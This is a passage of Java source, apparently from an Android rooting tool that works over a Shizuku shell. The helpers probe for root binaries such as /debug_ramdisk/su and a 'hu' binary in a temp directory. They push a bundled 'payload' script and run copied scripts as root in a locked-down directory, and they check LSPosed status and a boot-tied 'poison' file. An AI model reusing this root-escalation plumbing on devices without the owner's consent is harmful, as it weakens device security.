    private String findHuBinary() {
        for (String cand : new String[]{RDIR + "/hu", "/data/local/tmp/hu"}) {
            Shell.Result t = Shell.run("test -x " + cand + " && echo OK", ROOT_PROBE_TIMEOUT_MS);
            if (t.timedOut || t.error != null || !t.out.trim().equals("OK")) {
                continue;
            }
            if (rootChannelOk(cand + " -c id")) {
                return cand;
            }
        }
        return null;
    }

    /** 状态卡探测用：通过 root 通道运行共享脚本 --status，返回输出；不可用/超时返回 null。 */
    String probeLsposedStatus() {
        String cmd = "sh " + RROOT + "/" + LSPOSED_SCRIPT + " --status";
        Shell.Result r = null;
        Shell.Result id = Shell.run("id", ROOT_PROBE_TIMEOUT_MS);
        if (id.timedOut || id.error != null) {
            return null;
        }
        if (id.out.contains("uid=0")) {
            r = Shell.run(cmd, 15000);
        } else {
            String huBin = findHuBinary();
            if (huBin != null) {
                r = Shell.run(huBin + " -c '" + cmd + "'", 15000);
            } else if (rootChannelOk("/debug_ramdisk/su -c id")) {
                r = Shell.run("/debug_ramdisk/su -c '" + cmd + "'", 15000);
            } else {
                return null;
            }
        }
        if (r == null || r.timedOut || r.error != null) {
            return null;
        }
        return r.out;
    }

    /** 有界探测 root 通道，超时/通信错误视为不可用（不要用 180s 的 sh() 把界面卡死）。 */
    private boolean rootChannelOk(String cmd) {
        Shell.Result r = Shell.run(cmd, ROOT_PROBE_TIMEOUT_MS);
        return !r.timedOut && r.error == null && r.out.contains("uid=0");
    }

    private void pushLsposedScript(Context ctx) throws Exception {
        pushAsset(ctx, "payload/" + LSPOSED_SCRIPT, RDIR + "/" + LSPOSED_SCRIPT, 0700);
    }

    // ---------------------------------------------------------------- helpers

    /** 把脚本内容写到 shell 侧，再由 root 拷进 0700 的 RROOT 并执行。 */
    private String runRootScript(String name, String content) throws Abort {
        try {
            Shell.write(RDIR + "/" + name, content, 0700);
        } catch (Exception e) {
            throw new Abort("写入脚本 " + name + " 失败: " + e.getMessage());
        }
        String cmd = "mkdir -p " + RROOT + " && chmod 700 " + RROOT + " && chown 0:0 " + RROOT
                + " && cp " + RDIR + "/" + name + " " + RROOT + "/" + name
                + " && chmod 700 " + RROOT + "/" + name + " && chown 0:0 " + RROOT + "/" + name
                + " && sh " + RROOT + "/" + name;
        return rootExec(cmd);
    }

    private void pushAsset(Context ctx, String assetPath, String dest, int mode) throws Exception {
        try (InputStream in = ctx.getAssets().open(assetPath)) {
            Shell.push(in, dest, mode);
        }
        log("  推送 " + dest);
    }

    /** 执行命令；超时或 Shizuku 通信错误直接中止流程（非零退出码由调用方判断）。 */
    private String sh(String cmd) throws Abort {
        Shell.Result r = Shell.run(cmd, 180000);
        if (r.timedOut) {
            throw new Abort("设备端命令超时（" + cmd + "）");
        }
        if (r.error != null) {
            throw new Abort("设备端执行失败: " + r.error);
        }
        return r.out;
    }

    private boolean deviceExists(String path) throws Abort {
        Shell.Result r = Shell.run("test -e '" + path + "' && echo YES || echo NO", 20000);
        if (r.timedOut || r.error != null) {
            throw new Abort("无法确认设备文件状态: " + (r.timedOut ? "超时" : r.error));
        }
        String t = r.out.trim();
        if (!t.equals("YES") && !t.equals("NO")) {
            throw new Abort("无法确认设备文件状态: " + path + " -> " + t);
        }
        return t.equals("YES");
    }

    /** poison 文件内容是创建时的 boot_id（见 preload.c poison_mark）；与当前不同才是上个 boot 残留。 */
    private boolean isPoisonStale() throws Abort {
        String cur = sh("cat /proc/sys/kernel/random/boot_id").trim();
        String saved = sh("cat '" + POISON + "' 2>/dev/null").trim();
        if (cur.isEmpty() || saved.isEmpty()) {
            return false; // 读不出来按本 boot 残留处理（保守）
        }
        return !cur.equals(saved);
    }

    /** 以 root 执行一条简单命令（不加引号嵌套的固定字符串用）。 */
    private void rootRun(String cmd) throws Abort {
        rootExec(cmd);
    }

    private boolean waitPidGone(String pidFile, long timeoutMs) throws Abort {
        long deadline = System.currentTimeMillis() + timeoutMs;
        while (System.currentTimeMillis() < deadline) {
            String pid = sh("cat '" + pidFile + "' 2>/dev/null").trim();
            if (pid.isEmpty() || !pid.matches("\\d+")) {
                return true;
            }
            String st = sh("kill -0 " + pid + " 2>/dev/null && echo ALIVE || echo DEAD").trim();
            if ("DEAD".equals(st)) {
                return true;
            }
            sleep(500);
        }
        return false;
    }

    private static void sleep(long ms) {
        try {
            Thread.sleep(ms);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }

    private static String isoBuild(String unameV) {
        if (unameV == null) {
            return null;
        }
        String[] months = {"Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"};
        String[] tok = unameV.trim().split("\\s+");
        int mon = -1;
        int day = -1;
        int year = -1;
        for (int i = 0; i < tok.length; i++) {
            int m = indexOf(months, tok[i]);
            if (m >= 0) {
                mon = m;
                if (i + 1 < tok.length) {
                    try {
                        day = Integer.parseInt(tok[i + 1]);
                    } catch (NumberFormatException ignored) {
                    }
                }
            }
            if (tok[i].matches("20\\d\\d")) {
                year = Integer.parseInt(tok[i]);
            }
        }
        if (mon < 0 || day < 0 || year < 0) {
            return null;
        }
        return String.format(Locale.US, "%04d-%02d-%02d", year, mon + 1, day);
    }

    private static int indexOf(String[] arr, String v) {
        for (int i = 0; i < arr.length; i++) {
            if (arr[i].equals(v)) {
                return i;
            }
        }
        return -1;
    }

    private void step(String title) {
        log("");
        log("==== " + title + " ====");
        log("");
    }

    private void setPhase(String p, boolean run) {
        phase = p;
        main.post(() -> {
            for (Sink s : sinks) {
                s.onPhase(p, run);
            }
        });
    }

    private void log(String line) {
        if (line == null) {
            line = "";
        }
        String[] lines = line.split("\n", -1);
        for (String l : lines) {
            final String stamped;
            synchronized (bufferLock) {
                stamped = timeFmt.format(new Date()) + "  " + l;
                buffer.addLast(stamped);
                while (buffer.size() > 4000) {
                    buffer.removeFirst();
                }
                OutputStreamWriter w = logWriter;
                if (w != null) {
                    try {
                        w.write(stamped);
                        w.write("\n");
                        w.flush();
                    } catch (Exception ignored) {
                    }
                }
            }
            Log.i(TAG, l);
            main.post(() -> {
                for (Sink s : sinks) {
                    s.onLog(stamped);
                }
            });
        }
    }

    private void openLogFile(Context ctx) {
        try {
            File dir = new File(ctx.getFilesDir(), "logs");
            if (!dir.exists() && !dir.mkdirs()) {
                return;
            }
            File f = new File(dir, "root_" + new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(new Date()) + ".log");
            FileOutputStream fos = new FileOutputStream(f);
            synchronized (bufferLock) {
                logWriter = new OutputStreamWriter(fos);
            }
            log("日志文件: " + f.getAbsolutePath());
        } catch (Exception e) {
            Log.w(TAG, "open log failed", e);
        }
    }

    private void closeLogFile() {
        OutputStreamWriter w;
        synchronized (bufferLock) {
            w = logWriter;
            logWriter = null;
        }
        if (w != null) {
            try {
                w.flush();
                w.close();
            } catch (Exception ignored) {
            }
        }
    }
}
